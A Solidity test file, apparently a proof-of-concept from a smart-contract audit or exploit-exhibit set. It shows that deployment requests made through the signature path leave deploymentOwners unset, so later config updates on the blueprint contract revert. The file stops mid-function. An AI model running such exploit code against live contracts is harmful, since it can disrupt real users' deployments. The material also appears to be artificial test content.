// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L02_r1 is ExhibitHarness {
    uint256 constant PK = 0xA11CE;
    address signer;
    address worker = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        signer = vm.addr(PK);
        _attacker(signer);
        _victim(signer);
        _protocol(address(blueprint));

        // admin setup: enable mockToken, zero costs so update can succeed if owner is set
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        // BEFORE: request created via createAgentWithToken (deploymentOwners IS set)
        bytes32 pid1 = keccak256("proj1");
        bytes32 req1 = _createViaToken(pid1);
        _pickup(pid1, req1);
        bool okBefore = _probe("updateConfig", address(blueprint), _buildUpdate(pid1, req1, "cfg1"));
        assertTrue(okBefore, "before update should succeed");

        // ATTACK: request created via createProjectIDAndDeploymentRequestWithSig (deploymentOwners NOT set)
        bytes32 pid2 = keccak256("proj2");
        bytes32 req2 = _createViaSig(pid2);
        _pickup(pid2, req2);
        bool okAfter = _probe("updateConfig", address(blueprint), _buildUpdate(pid2, req2, "cfg2"));
        assertFalse(okAfter, "after update should revert because deploymentOwners unset");
    }

    function _createViaToken(bytes32 pid) private returns (bytes32) {
        vm.prank(signer);
        return blueprint.createAgentWithToken(
            pid, "prop", address(0), "app.crestal.network", address(mockToken)
        );
    }

    function _createViaSig(bytes32 pid) private returns (bytes32) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, "prop", "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s